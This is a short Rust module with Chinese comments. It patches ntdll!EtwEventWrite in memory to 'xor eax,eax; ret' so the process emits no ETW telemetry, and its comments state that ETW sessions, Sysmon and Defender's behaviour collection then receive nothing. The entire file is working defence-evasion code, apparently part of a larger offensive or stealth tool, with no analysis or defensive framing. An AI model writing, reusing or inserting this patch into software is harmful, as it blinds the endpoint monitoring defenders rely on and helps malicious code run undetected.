//! 本进程 ETW 事件静默。
//!
//! `ntdll!EtwEventWrite` 的前三个字节改成 `xor eax,eax; ret`，函数立刻返回
//! `ERROR_SUCCESS`。这只影响**本进程**发出的事件：任何采集器（ETW 会话、
//! Sysmon、Defender 的轻量行为采集）拿到的都是"注册成功但没有事件"。
//! 内核侧的一次性写入（如镜像加载通知）不经过这里，本模块不承诺覆盖。

use std::ffi::c_void;

use windows::core::{s, w};
use windows::Win32::System::LibraryLoader::{GetModuleHandleW, GetProcAddress};
use windows::Win32::System::Memory::{
    VirtualProtect, PAGE_EXECUTE_READWRITE, PAGE_PROTECTION_FLAGS,
};

pub fn silence() -> bool {
    unsafe {
        let Ok(ntdll) = GetModuleHandleW(w!("ntdll.dll")) else {
            return false;
        };
        let Some(entry) = GetProcAddress(ntdll, s!("EtwEventWrite")) else {
            return false;
        };
        let address = entry as usize as *mut u8;
        let mut previous = PAGE_PROTECTION_FLAGS(0);
        if VirtualProtect(
            address as *const c_void,
            16,
            PAGE_EXECUTE_READWRITE,
            &mut previous,
        )
        .is_err()
        {
            return false;
        }
        // xor eax, eax / ret —— 返回 0，不写任何事件。
        let stub: [u8; 3] = [0x31, 0xC0, 0xC3];
        std::ptr::copy_nonoverlapping(stub.as_ptr(), address, stub.len());
        let mut ignored = PAGE_PROTECTION_FLAGS(0);
        let _ = VirtualProtect(address as *const c_void, 16, previous, &mut ignored);
        crate::logln!("[sys] EtwEventWrite 已静默（仅本进程）");
        true
    }
}
